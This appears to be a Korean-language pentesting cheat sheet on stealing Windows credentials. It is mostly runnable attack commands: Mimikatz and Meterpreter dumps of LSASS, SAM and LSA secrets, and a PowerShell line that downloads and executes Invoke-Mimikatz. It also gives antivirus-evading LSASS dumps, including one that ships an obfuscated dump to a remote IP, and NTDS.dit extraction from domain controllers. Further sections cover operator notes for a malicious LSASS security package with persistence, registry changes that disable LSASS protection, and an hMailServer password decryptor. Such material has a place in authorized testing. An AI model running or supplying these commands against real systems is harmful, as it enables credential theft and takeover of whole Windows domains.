# <span class="translation-source-anchor" id="stealing-windows-credentials"></span>Windows 자격 증명 탈취

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="credentials-mimikatz"></span>Mimikatz 자격 증명

```bash
#Elevate Privileges to extract the credentials
privilege::debug #This should give am error if you are Admin, butif it does, check if the SeDebugPrivilege was removed from Admins
token::elevate
#Extract from lsass (memory)
sekurlsa::logonpasswords
#Extract from lsass (service)
lsadump::lsa /inject
#Extract from SAM
lsadump::sam
#One liner
mimikatz "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"
```

**Mimikatz로 할 수 있는 다른 작업은** [**이 페이지**](credentials-mimikatz.md)에서 확인하세요.

### Invoke-Mimikatz

```bash
IEX (New-Object System.Net.Webclient).DownloadString('https://raw.githubusercontent.com/clymb3r/PowerShell/master/Invoke-Mimikatz/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds #Dump creds from memory
Invoke-Mimikatz -Command '"privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"'
```

[**가능한 자격 증명 보호 방법은 여기에서 알아보세요.**](credentials-protections.md) **이러한 보호 기능은 Mimikatz가 일부 자격 증명을 추출하지 못하게 할 수 있습니다.**

## <span class="translation-source-anchor" id="credentials-with-meterpreter"></span>Meterpreter를 사용한 자격 증명

제가 만든 [**Credentials 플러그인**](https://github.com/carlospolop/MSF-Credentials) **을** 사용하여 피해자 내부에서 **암호와 해시를 검색**하세요.

```bash
#Credentials from SAM
post/windows/gather/smart_hashdump
hashdump

#Using kiwi module
load kiwi
creds_all
kiwi_cmd "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam"

#Using Mimikatz module
load mimikatz
mimikatz_command -f "sekurlsa::logonpasswords"
mimikatz_command -f "lsadump::lsa /inject"
mimikatz_command -f "lsadump::sam"
```

## <span class="translation-source-anchor" id="bypassing-av"></span>백신 우회

### Procdump + Mimikatz

[**SysInternals** ](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite) **의 Procdump**는 **합법적인 Microsoft 도구**이므로 Defender에서 탐지되지 않습니다.\
이 도구로 **lsass 프로세스를 덤프**하고, **덤프 파일을 다운로드**한 다음, 덤프 파일에서 **자격 증명을 로컬에서** **추출**할 수 있습니다.

[SharpDump](https://github.com/GhostPack/SharpDump)를 사용할 수도 있습니다.

```bash:Dump lsass
#Local
C:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
#Remote, mount https://live.sysinternals.com which contains procdump.exe
net use Z: https://live.sysinternals.com
Z:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
# Get it from webdav
\\live.sysinternals.com\tools\procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

```c:Extract credentials from the dump
//Load the dump
mimikatz # sekurlsa::minidump lsass.dmp
//Extract credentials
mimikatz # sekurlsa::logonPasswords
```

이 프로세스는 [SprayKatz](https://github.com/aas-n/spraykatz)를 사용하면 자동으로 수행됩니다: `./spraykatz.py -u H4x0r -p L0c4L4dm1n -t 192.168.1.0/24`

**참고**: 일부 **백신**은 **procdump.exe로 lsass.exe를 덤프하는 행위**를 **악성으로** **탐지할** 수 있습니다. 이는 **"procdump.exe"와 "lsass.exe" 문자열을** **탐지**하기 때문입니다. 따라서 lsass.exe의 **PID**를 **인수**로 **전달**하는 것이 **더 은밀합니다** procdump에 **전달하는 것이** **lsass.exe라는 이름을 사용하는 것보다**.

### <span class="translation-source-anchor" id="dumping-lsass-with-comsvcsdll"></span>**comsvcs.dll**로 lsass 덤프하기

`C:\Windows\System32`에 있는 **comsvcs.dll**이라는 DLL은 충돌이 발생했을 때 **프로세스 메모리를 덤프하는** 역할을 합니다. 이 DLL에는 **`MiniDumpW`** 라는 **함수**가 포함되어 있으며, 이 함수는 `rundll32.exe`를 사용해 호출하도록 설계되었습니다.\
처음 두 인수는 사용해도 상관없지만, 세 번째 인수는 세 부분으로 나뉩니다. 덤프할 프로세스 ID가 첫 번째 부분이고, 덤프 파일 위치가 두 번째 부분이며, 세 번째 부분에는 반드시 **full**이라는 단어를 지정해야 합니다. 다른 선택지는 없습니다.\
이 세 부분을 파싱하면 DLL이 덤프 파일을 생성하고 지정된 프로세스의 메모리를 해당 파일로 전송합니다.\
**comsvcs.dll**을 사용하면 lsass 프로세스를 덤프할 수 있으므로, procdump를 업로드해 실행할 필요가 없습니다. 이 방법은 [https://en.hackndo.com/remote-lsass-dump-passwords/](https://en.hackndo.com/remote-lsass-dump-passwords)에 자세히 설명되어 있습니다.<sup>[[9]](#references)</sup>

실행에는 다음 명령을 사용합니다:

```bash
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump <lsass pid> lsass.dmp full
```

**이 프로세스를 자동화하려면** [**lssasy**](https://github.com/Hackndo/lsassy)를 사용할 수 있습니다.

**서수 기반 호출:** `rundll32.exe`는 `MiniDump`를 지정하는 대신 `#+000024`를 사용해 동일한 `comsvcs.dll` 내보내기를 호출할 수 있습니다. 보고된 사례에서는 `tasklist`와 `find`로 LSASS PID를 확인했습니다. 이는 명령줄만 바꿀 뿐, LSASS 덤프에 필요한 접근 권한은 바꾸지 않습니다. 출력 파일의 확장자가 `.dmp`일 필요는 없습니다.<sup>[[19]](#references)</sup>

```cmd
rundll32.exe C:\Windows\System32\comsvcs.dll,#+000024 <lsass_pid> C:\Windows\Temp\lsass.dmp full
```

### <span class="translation-source-anchor" id="dumping-lsass-with-task-manager"></span>**작업 관리자로 lsass 덤프하기**

1. 작업 표시줄을 마우스 오른쪽 버튼으로 클릭한 다음 작업 관리자를 클릭합니다.
2. 자세히를 클릭합니다.
3. 프로세스 탭에서 "로컬 보안 기관 프로세스"를 검색합니다.
4. "로컬 보안 기관 프로세스"를 마우스 오른쪽 버튼으로 클릭한 다음 "덤프 파일 만들기"를 클릭합니다.

### <span class="translation-source-anchor" id="dumping-lsass-with-procdump"></span>procdump로 lsass 덤프하기

[Procdump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump)는 Microsoft 서명 바이너리이며 [sysinternals](https://docs.microsoft.com/en-us/sysinternals/) 제품군에 포함되어 있습니다.

이미 존재하는 전체 시스템 크래시 덤프나 접근 가능한 사용자 폴더에 저장된 압축 사본에는 오프라인 분석에 사용할 자격 증명 정보가 남아 있을 수 있습니다. `MEMORY.DMP` 및 `MEMORY.7z` 같은 파일 이름은 검토할 단서일 뿐입니다. 출처와 접근 권한을 확인하고, 사용 가능하거나 최신 자격 증명이 들어 있다고 단정하지 마세요.

```
Get-Process -Name LSASS
.\procdump.exe -ma 608 lsass.dmp
```

## <span class="translation-source-anchor" id="offline-credential-extraction-from-vm-snapshots"></span>VM 스냅샷에서 오프라인으로 자격 증명 추출하기

읽을 수 있는 VM 백업에는 실행 중인 게스트나 LSASS에 접근하지 않아도 저장된 **게스트 메모리 이미지**가 포함되어 있을 수 있습니다. VMware의 경우 `.vmsn` 스냅샷 메타데이터와 함께 존재할 수 있는 `.vmem` 파일을 찾으세요. 둘 중 어느 것도 `.vmdk` 디스크 이미지와 혼동하지 마세요. `VMkatz`는 스냅샷 또는 VM 디렉터리 입력을 분석하고 게스트 메모리에서 해시 및 티켓과 같은 [Windows 로그온 세션 자격 증명](credentials-mimikatz.md)을 복구할 수 있습니다. 또한 가상 디스크에서 SAM/LSA 정보를 검사할 수도 있습니다. 필요한 것은 백업 파일에 대한 접근 권한이지, 실행 중인 VM의 디버그 권한이 아닙니다.<sup>[[17]](#references)[[18]](#references)</sup>

```bash
vmkatz snapshot.vmsn
vmkatz --disk disk.vmdk snapshot.vmsn   # Resolve paged-out data when a disk is available
vmkatz /path/to/vm-directory/          # Discover supported VM files
```

Checkpoint의 예에서는 독립 실행형 VM 스냅샷에서 **로컬** 관리자 NT 해시를 복구했습니다. 별도로 암호 재사용을 확인한 후에야 도메인에 인증할 수 있었습니다. 백업에서 얻은 로컬 해시가 본질적으로 도메인 자격 증명인 것은 아닙니다. 메모리가 제한된 호스트에서는 VMkatz가 페이지를 조금씩 스캔하고 해제할 수 있지만, 스냅샷을 더 큰 분석용 호스트로 복사하는 편이 나을 수도 있습니다.<sup>[[17]](#references)[[18]](#references)</sup>

## <span class="translation-source-anchor" id="dumpin-lsass-with-pplblade"></span>PPLBlade로 lsass 덤프하기

[**PPLBlade**](https://github.com/tastypepperoni/PPLBlade)는 메모리 덤프를 난독화하고 디스크에 저장하지 않은 채 원격 워크스테이션으로 전송할 수 있는 보호된 프로세스 덤프 도구입니다.

**주요 기능**:

1. PPL 보호 우회
2. Defender의 시그니처 기반 탐지를 피하기 위해 메모리 덤프 파일 난독화
3. RAW 및 SMB 업로드 방식으로 메모리 덤프를 디스크에 저장하지 않고 업로드하기(파일리스 덤프)

```bash
PPLBlade.exe --mode dump --name lsass.exe --handle procexp --obfuscate --dumpmode network --network raw --ip 192.168.1.17 --port 1234
```

## <span class="translation-source-anchor" id="lalsdumper--ssp-based-lsass-dumping-without-minidumpwritedump"></span>LalsDumper – MiniDumpWriteDump를 사용하지 않는 SSP 기반 LSASS 덤프 도구

Ink Dragon은 `MiniDumpWriteDump`를 호출하지 않는 3단계 덤프 도구 **LalsDumper**를 배포합니다. 따라서 해당 API에 설정된 EDR 후킹은 작동하지 않습니다.<sup>[[3]](#references)</sup>

1. **1단계 로더(`lals.exe`)** – `fdp.dll`에서 소문자 `d` 32개로 이루어진 자리 표시자를 찾아 절대 경로 `rtu.txt`로 덮어쓴 다음, 패치된 DLL을 `nfdp.dll`로 저장하고 `AddSecurityPackageA("nfdp","fdp")`를 호출합니다. 이렇게 하면 **LSASS**가 악성 DLL을 새 보안 지원 공급자(SSP)로 로드합니다.
2. **LSASS 내부의 2단계** – LSASS가 `nfdp.dll`을 로드하면 DLL이 `rtu.txt`를 읽고 각 바이트를 `0x20`과 XOR한 뒤, 디코딩된 블롭을 메모리에 매핑하고 실행을 넘깁니다.
3. **3단계 덤프 도구** – 매핑된 페이로드는 해시된 API 이름(`seed = 0xCD7815D6; h ^= (ch + ror32(h,8))`)에서 확인한 **직접 시스템 호출**을 사용해 MiniDump 로직을 재구현합니다. `Tom`이라는 전용 내보내기 함수는 `%TEMP%\<pid>.ddt`를 열고, 압축된 LSASS 덤프를 파일로 스트리밍한 다음 핸들을 닫아 나중에 유출할 수 있게 합니다.

운영자 참고 사항:

* `lals.exe`, `fdp.dll`, `nfdp.dll`, `rtu.txt`를 같은 디렉터리에 두세요. 1단계에서 하드코딩된 자리 표시자를 `rtu.txt`의 절대 경로로 바꾸므로, 파일을 분리하면 체인이 작동하지 않습니다.
* `nfdp`를 `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages`에 추가해 등록합니다. 이 값을 직접 설정하면 부팅할 때마다 LSASS가 SSP를 다시 로드하도록 할 수 있습니다.
* `%TEMP%\*.ddt` 파일은 압축된 덤프입니다. 로컬에서 압축을 푼 다음 Mimikatz/Volatility에 넣어 자격 증명을 추출하세요.
* `lals.exe`를 실행하려면 관리자 권한과 SeTcb 권한이 있어야 `AddSecurityPackageA`가 성공합니다. 호출이 반환되면 LSASS가 투명하게 악성 SSP를 로드하고 2단계를 실행합니다.
* 디스크에서 DLL을 삭제해도 LSASS에서 제거되지는 않습니다. 레지스트리 항목을 삭제하고 LSASS를 다시 시작(재부팅)하거나, 장기 지속성을 위해 그대로 두세요.

## CrackMapExec

### <span class="translation-source-anchor" id="dump-sam-hashes"></span>SAM 해시 덤프

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --sam
```

### <span class="translation-source-anchor" id="dump-lsa-secrets"></span>LSA 비밀 덤프

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --lsa
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-from-target-dc"></span>대상 DC에서 NTDS.dit 덤프

```
cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds
#~ cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds vss
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-password-history-from-target-dc"></span>대상 DC에서 NTDS.dit 암호 기록 덤프

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-history
```

### <span class="translation-source-anchor" id="show-the-pwdlastset-attribute-for-each-ntdsdit-account"></span>각 NTDS.dit 계정의 pwdLastSet 특성 표시

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-pwdLastSet
```

## <span class="translation-source-anchor" id="stealing-sam--system"></span>SAM 및 SYSTEM 탈취

이 파일은 _C:\windows\system32\config\SAM_ 및 _C:\windows\system32\config\SYSTEM에_ **위치**해야 합니다. 하지만 파일이 보호되어 있으므로 **일반적인 방법으로 복사할 수는 없습니다** .

### <span class="translation-source-anchor" id="from-registry"></span>레지스트리에서

이 파일들을 탈취하는 가장 쉬운 방법은 레지스트리에서 복사본을 가져오는 것입니다:

```
reg save HKLM\sam sam
reg save HKLM\system system
reg save HKLM\security security
```

해당 파일을 Kali 머신에 **다운로드**한 다음, 다음을 사용해 **해시를 추출**하세요:

```
samdump2 SYSTEM SAM
impacket-secretsdump -sam sam -security security -system system LOCAL
```

### <span class="translation-source-anchor" id="volume-shadow-copy"></span>볼륨 섀도 복사본

이 서비스를 사용해 보호된 파일을 복사할 수 있습니다. 관리자 권한이 필요합니다.

읽을 수 있는 네트워크 공유에 이미 노출된 스냅샷을 사용하는 다른 워크플로는 [SMB 이전 버전](../../network-services-pentesting/pentesting-smb/#read-previous-versions-exposed-by-a-share)을 참조하세요.

#### <span class="translation-source-anchor" id="using-vssadmin"></span>vssadmin 사용

vssadmin 바이너리는 Windows Server 버전에서만 사용할 수 있습니다.

```bash
vssadmin create shadow /for=C:
#Copy SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SAM C:\Extracted\SAM
#Copy SYSTEM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SYSTEM C:\Extracted\SYSTEM
#Copy ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\ntds\ntds.dit C:\Extracted\ntds.dit

# You can also create a symlink to the shadow copy and access it
mklink /d c:\shadowcopy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
```

하지만 **Powershell**에서도 같은 작업을 할 수 있습니다. 아래는 **SAM 파일을 복사하는 방법**의 예입니다(사용한 하드 드라이브는 "C:"이고, C:\users\Public에 저장됩니다). 이 방법으로 보호된 파일을 무엇이든 복사할 수 있습니다:

```bash
$service=(Get-Service -name VSS)
if($service.Status -ne "Running"){$notrunning=1;$service.Start()}
$id=(gwmi -list win32_shadowcopy).Create("C:\","ClientAccessible").ShadowID
$volume=(gwmi win32_shadowcopy -filter "ID='$id'")
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\sam" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\system" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\ntds\ntds.dit" C:\Users\Public
$volume.Delete();if($notrunning -eq 1){$service.Stop()}
```

책에 나온 코드: [https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)<sup>[[7]](#references)</sup>

### Invoke-NinjaCopy

마지막으로 [**PS 스크립트 Invoke-NinjaCopy**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-NinjaCopy.ps1)를 사용해 SAM, SYSTEM 및 ntds.dit의 복사본을 만들 수도 있습니다.

```bash
Invoke-NinjaCopy.ps1 -Path "C:\Windows\System32\config\sam" -LocalDestination "c:\copy_of_local_sam"
```

## <span class="translation-source-anchor" id="active-directory-credentials---ntdsdit"></span>**Active Directory 자격 증명 - NTDS.dit**

**NTDS.dit** 파일은 **Active Directory**의 핵심으로 알려져 있으며, 사용자 개체와 그룹 및 그룹 구성원에 관한 중요한 데이터를 보관합니다. 도메인 사용자의 **암호 해시**도 이 파일에 저장됩니다. 이 파일은 **확장 가능 저장소 엔진(ESE)** 데이터베이스이며 **_%SystemRoom%/NTDS/ntds.dit_** 에 있습니다.

이 데이터베이스에는 세 가지 주요 테이블이 있습니다:

- **Data 테이블**: 사용자 및 그룹과 같은 개체에 관한 세부 정보를 저장합니다.
- **Link 테이블**: 그룹 구성원 관계와 같은 연결 정보를 추적합니다.
- **SD 테이블**: 각 개체의 **보안 설명자**를 저장하여 저장된 개체의 보안과 액세스 제어를 보장합니다.

Christoffer Andersson의 데이터베이스 계층 연구에서는 이러한 테이블과 버전별 동작을 더 자세히 설명합니다.<sup>[[8]](#references)</sup>

Windows는 해당 파일과 상호 작용할 때 _Ntdsa.dll_ 을 사용하며, 이는 _lsass.exe_ 에서 사용됩니다. 그러면 **일부** **NTDS.dit** 파일이 **`lsass` 메모리 내부에** 위치할 수 있습니다(성능 향상을 위해 **캐시**를 사용하므로 최근에 액세스한 데이터를 찾을 수 있을 것입니다).

#### <span class="translation-source-anchor" id="decrypting-the-hashes-inside-ntdsdit"></span>NTDS.dit 내부의 해시 복호화

해시는 세 번 암호화됩니다:

1. **BOOTKEY**와 **RC4**를 사용해 암호화 키(**PEK**)를 복호화합니다.
2. **해시**를 **PEK**와 **RC4**를 사용해 복호화합니다.
3. **해시**를 **DES**를 사용해 복호화합니다.

**PEK**는 **모든 도메인 컨트롤러에서 동일한 값**이지만, 해당 도메인 컨트롤러에 특화된 키로 **암호화되어** **NTDS.dit** 안에 저장되며, DC별 해당 도메인 컨트롤러의 **SYSTEM** 하이브에서 가져온 **BOOTKEY** . 따라서 자격 증명을 추출하려면 **NTDS.dit**와 **SYSTEM** (`C:\Windows\System32\config\SYSTEM`)이 모두 필요합니다.

별도의 [커널 핸들 테이블 리디렉션 기법](../../binary-exploitation/windows-kernel-exploitation/file-handle-table-object-redirection.md)을 사용하면 VSS 없이 이미 열린 NTDS 파일 객체를 복사할 수 있지만, 도메인 컨트롤러에서 임의 커널 읽기/쓰기 프리미티브가 필요합니다.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="copying-ntdsdit-using-ntdsutil"></span>Ntdsutil을 사용해 NTDS.dit 복사하기

Windows Server 2008부터 사용할 수 있습니다.

```bash
ntdsutil "ac i ntds" "ifm" "create full c:\copy-ntds" quit quit
```

[**볼륨 섀도 복사본**](#stealing-sam-and-system) 기법을 사용해 **ntds.dit** 파일을 복사할 수도 있습니다. **SYSTEM 파일** 사본도 필요하다는 점을 기억하세요(다시 말해, [**레지스트리에서 덤프하거나 볼륨 섀도 복사본**](#stealing-sam-and-system) 기법을 사용하세요).

### <span class="translation-source-anchor" id="extracting-hashes-from-ntdsdit"></span>**NTDS.dit에서 해시 추출하기**

**NTDS.dit** 및 **SYSTEM** 파일을 **확보**한 후에는 _secretsdump.py_ 와 같은 도구를 사용해 **해시를 추출**할 수 있습니다.

```bash
secretsdump.py LOCAL -ntds ntds.dit -system SYSTEM -outputfile credentials.txt
```

유효한 도메인 관리자 계정을 사용해 **해시를 자동으로 추출**할 수도 있습니다.

```
secretsdump.py -just-dc-ntlm <DOMAIN>/<USER>@<DOMAIN_CONTROLLER>
```

**용량이 큰 NTDS.dit 파일**은 [gosecretsdump](https://github.com/c-sto/gosecretsdump)를 사용해 추출하는 것이 좋습니다.

마지막으로 **Metasploit 모듈** _post/windows/gather/credentials/domain_hashdump_ 또는 **mimikatz** `lsadump::lsa /inject`를 사용할 수도 있습니다.

### <span class="translation-source-anchor" id="extracting-domain-objects-from-ntdsdit-to-an-sqlite-database"></span>**NTDS.dit에서 도메인 객체를 추출해 SQLite 데이터베이스로 저장하기**

[ntdsdotsqlite](https://github.com/almandin/ntdsdotsqlite)를 사용하면 NTDS 객체를 SQLite 데이터베이스로 추출할 수 있습니다. 비밀 정보뿐만 아니라 객체 전체와 해당 속성도 추출되므로, 원시 NTDS.dit 파일을 확보한 후 추가 정보를 추출하는 데 유용합니다.

```
ntdsdotsqlite ntds.dit -o ntds.sqlite --system SYSTEM.hive
```

`SYSTEM` 하이브는 선택 사항이지만, 비밀 정보(NT 및 LM 해시, 일반 텍스트 비밀번호와 같은 보조 자격 증명, Kerberos 또는 트러스트 키, NT 및 LM 비밀번호 기록)를 복호화하려면 필요합니다. 다른 정보와 함께 추출되는 데이터는 다음과 같습니다. 해시가 포함된 사용자 및 컴퓨터 계정, UAC 플래그, 마지막 로그온 및 비밀번호 변경 시각, 계정 설명, 이름, UPN, SPN, 그룹 및 재귀적 멤버십, 조직 구성 단위 트리 및 멤버십, 트러스트 유형, 방향 및 특성을 포함한 신뢰 도메인...

## Lazagne

[여기](https://github.com/AlessandroZ/LaZagne/releases)에서 바이너리를 다운로드하세요. 이 바이너리를 사용해 여러 소프트웨어에서 자격 증명을 추출할 수 있습니다.

```
lazagne.exe all
```

## <span class="translation-source-anchor" id="other-tools-for-extracting-credentials-from-sam-and-lsass"></span>SAM 및 LSASS에서 자격 증명을 추출하는 기타 도구

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Windows 자격 증명 편집기(WCE)

이 도구를 사용하면 메모리에서 자격 증명을 추출할 수 있습니다. 여기에서 다운로드하세요: [http://www.ampliasecurity.com/research/windows-credentials-editor/](https://www.ampliasecurity.com/research/windows-credentials-editor/)

### fgdump

SAM 파일에서 자격 증명 추출

```
You can find this binary inside Kali, just do: locate fgdump.exe
fgdump.exe
```

### PwDump

SAM 파일에서 자격 증명 추출

```
You can find this binary inside Kali, just do: locate pwdump.exe
PwDump.exe -o outpwdump -x 127.0.0.1
type outpwdump
```

### PwDump7

[ http://www.tarasco.org/security/pwdump_7](http://www.tarasco.org/security/pwdump_7)에서 다운로드하여 **실행하기만** 하면 비밀번호가 추출됩니다.

## <span class="translation-source-anchor" id="mining-idle-rdp-sessions-and-weakening-security-controls"></span>유휴 RDP 세션을 노리고 보안 제어를 약화하기

Ink Dragon의 FinalDraft RAT에는 `DumpRDPHistory` 태스커가 포함되어 있으며, 이 태스커의 기법은 레드팀 활동 전반에 유용합니다:<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="dumprdphistory-style-telemetry-collection"></span>DumpRDPHistory 스타일의 원격 측정 데이터 수집

* **아웃바운드 RDP 대상** – `HKU\<SID>\SOFTWARE\Microsoft\Terminal Server Client\Servers\*`에서 각 사용자 하이브를 파싱합니다. 각 하위 키에는 서버 이름, `UsernameHint`, 마지막 쓰기 타임스탬프가 저장됩니다. PowerShell로 FinalDraft의 로직을 재현할 수 있습니다:

  ```powershell
  Get-ChildItem HKU:\ | Where-Object { $_.Name -match "S-1-5-21" } | ForEach-Object {
      Get-ChildItem "${_.Name}\SOFTWARE\Microsoft\Terminal Server Client\Servers" -ErrorAction SilentlyContinue |
        ForEach-Object {
            $server = Split-Path $_.Name -Leaf
            $user = (Get-ItemProperty $_.Name).UsernameHint
            "OUT:$server:$user:$((Get-Item $_.Name).LastWriteTime)"
        }
  }
  ```

* **인바운드 RDP 증거** – `Microsoft-Windows-TerminalServices-LocalSessionManager/Operational` 로그를 조회하여 이벤트 ID **21** (로그온 성공) 및 **25** (연결 끊김)를 확인하고 누가 해당 컴퓨터를 관리했는지 파악합니다:

  ```powershell
  Get-WinEvent -LogName "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational" \
    | Where-Object { $_.Id -in 21,25 } \
    | Select-Object TimeCreated,@{n='User';e={$_.Properties[1].Value}},@{n='IP';e={$_.Properties[2].Value}}
  ```

어떤 도메인 관리자가 정기적으로 연결하는지 파악한 다음, 해당 관리자의 세션이 **연결 해제된** 상태로 남아 있을 때 LSASS를 덤프합니다(LalsDumper/Mimikatz 사용). CredSSP + NTLM 폴백으로 인해 검증자와 토큰이 LSASS에 남아 있으며, 이를 SMB/WinRM을 통해 재사용해 `NTDS.dit`를 가져오거나 도메인 컨트롤러에 지속성을 심을 수 있습니다.

### <span class="translation-source-anchor" id="registry-downgrades-targeted-by-finaldraft"></span>FinalDraft가 겨냥하는 레지스트리 설정 다운그레이드

같은 임플란트는 자격 증명 탈취를 쉽게 하기 위해 여러 레지스트리 키도 변조합니다:<sup>[[3]](#references)</sup>

```cmd
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 1 /f
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DSRMAdminLogonBehavior /t REG_DWORD /d 2 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f
```

* `DisableRestrictedAdmin=1`은 인바운드 RDP에서 Restricted Admin을 비활성화합니다. 이 설정은 해당 모드에서 해시 전달을 **활성화하지 않습니다** . 값을 `0`으로 설정하면 대상에서 Restricted Admin을 사용할 수 있지만, 클라이언트가 `/RestrictedAdmin`을 요청하거나 Restricted Admin을 요구하는 정책을 사용해야 합니다.<sup>[[14]](#references)</sup> 해시만으로는 원격 관리자 권한을 얻을 수 없습니다. 자세한 내용은 [RDP 인증 사전 요구 사항](../../network-services-pentesting/pentesting-rdp.md)을 참조하세요.<sup>[[15]](#references)</sup>
* `LocalAccountTokenFilterPolicy=1`은 UAC 토큰 필터링을 비활성화해 로컬 관리자에게 네트워크를 통한 제한 없는 토큰을 제공합니다.
* `DSRMAdminLogonBehavior=2`를 설정하면 DC가 온라인 상태일 때 DSRM 관리자가 로그온할 수 있어 공격자가 사용할 수 있는 또 다른 기본 제공 고권한 계정이 생깁니다.
* `RunAsPPL=0`은 LSASS PPL 보호 기능을 제거하므로 LalsDumper 같은 덤프 도구가 메모리에 쉽게 접근할 수 있습니다.

## <span class="translation-source-anchor" id="hmailserver-configuration-credentials-post-compromise"></span>hMailServer 구성 자격 증명(침해 후)

설치 구성에 따라 정확한 구성 파일인 `C:\Program Files\hMailServer\Bin\hMailServer.ini`, `C:\Program Files (x86)\hMailServer\Bin\hMailServer.ini`, `C:\ProgramData\hMailServer\hMailServer.ini`을 확인합니다. 읽을 수 있고 비어 있지 않은 `[Security] AdministratorPassword=` 값은 hMailServer 관리 비밀번호 해시이며, Windows Administrator 비밀번호의 증거는 아닙니다. 해당 자격 증명을 복구하더라도 Windows 계정으로 전환하려면 비밀번호 재사용 여부와 로그온 권한을 각각 검증해야 합니다.

SQL CE 데이터베이스를 사용하는 설치 환경에서는 INI 파일의 별도 `[Database] Password=` 값이 데이터베이스를 보호합니다. 레거시 설치 환경에서는 이 값이 정적 키 `THIS_KEY_IS_NOT_SECRET`과 4바이트 워드 엔디언 교환을 사용해 Blowfish로 암호화됩니다. INI 파일의 16진수 문자열을 사용해 다음 Python 스니펫을 실행합니다.<sup>[[2]](#references)</sup>

먼저 현재 계정으로 INI 파일과 해당 SQL CE `.sdf` 데이터베이스 **모두** 읽을 수 있는지 확인합니다. INI 비밀번호는 데이터베이스를 보호하며, 데이터베이스 내부에 저장된 사서함 계정 해시와는 별개입니다. 사용 중인 데이터베이스는 실시간 파일이 아니라 **복사본**을 검사하거나 업그레이드하세요.

```python
from Crypto.Cipher import Blowfish
import binascii

def swap4(data):
    return b"".join(data[i:i+4][::-1] for i in range(0, len(data), 4))
enc_hex = "HEX_FROM_HMAILSERVER_INI"
enc = binascii.unhexlify(enc_hex)
key = b"THIS_KEY_IS_NOT_SECRET"
plain = swap4(Blowfish.new(key, Blowfish.MODE_ECB).decrypt(swap4(enc))).rstrip(b"\x00")
print(plain.decode())
```

평문 비밀번호를 사용해 파일 잠금을 피하도록 SQL CE 데이터베이스를 복사하고, 32비트 공급자를 로드한 다음, 필요한 경우 업그레이드한 후 해시를 조회합니다.

```powershell
Copy-Item "C:\Program Files (x86)\hMailServer\Database\hMailServer.sdf" C:\Windows\Temp\
Add-Type -Path "C:\Program Files (x86)\Microsoft SQL Server Compact Edition\v4.0\Desktop\System.Data.SqlServerCe.dll"
$engine = New-Object System.Data.SqlServerCe.SqlCeEngine("Data Source=C:\Windows\Temp\hMailServer.sdf;Password=[DBPASS]")
$engine.Upgrade("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf")
$conn = New-Object System.Data.SqlServerCe.SqlCeConnection("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf;Password=[DBPASS]"); $conn.Open()
$cmd = $conn.CreateCommand(); $cmd.CommandText = "SELECT accountaddress,accountpassword FROM hm_accounts"; $cmd.ExecuteReader()
```

`accountpassword` 열은 hMailServer 해시 형식(hashcat 모드 `1421`)을 사용합니다. 크랙한 사서함 비밀번호를 Windows 사용자 계정으로 전환하는 데 활용할 수 있는 경우는 해당 비밀번호를 로컬/도메인 계정에서도 재사용하고, 그 계정에 필요한 원격 로그온 권한이 있는 경우뿐입니다.

## <span class="translation-source-anchor" id="lsa-logon-callback-interception-lsaaplogonuserex2"></span>LSA 로그온 콜백 가로채기(LsaApLogonUserEx2)

일부 도구는 LSA 로그온 콜백 `LsaApLogonUserEx2`를 가로채 **평문 로그온 비밀번호**를 캡처합니다. 이 방식은 인증 패키지 콜백을 후킹하거나 래핑해 **로그온 중에** 자격 증명을 (해시하기 전에) 캡처한 다음 디스크에 쓰거나 작업자에게 반환하는 것입니다. 일반적으로 LSA에 삽입하거나 등록하는 헬퍼를 구현한 뒤, 사용자 이름, 도메인, 비밀번호와 함께 각 대화형/네트워크 로그온 성공 이벤트를 기록합니다.<sup>[[1]](#references)</sup>

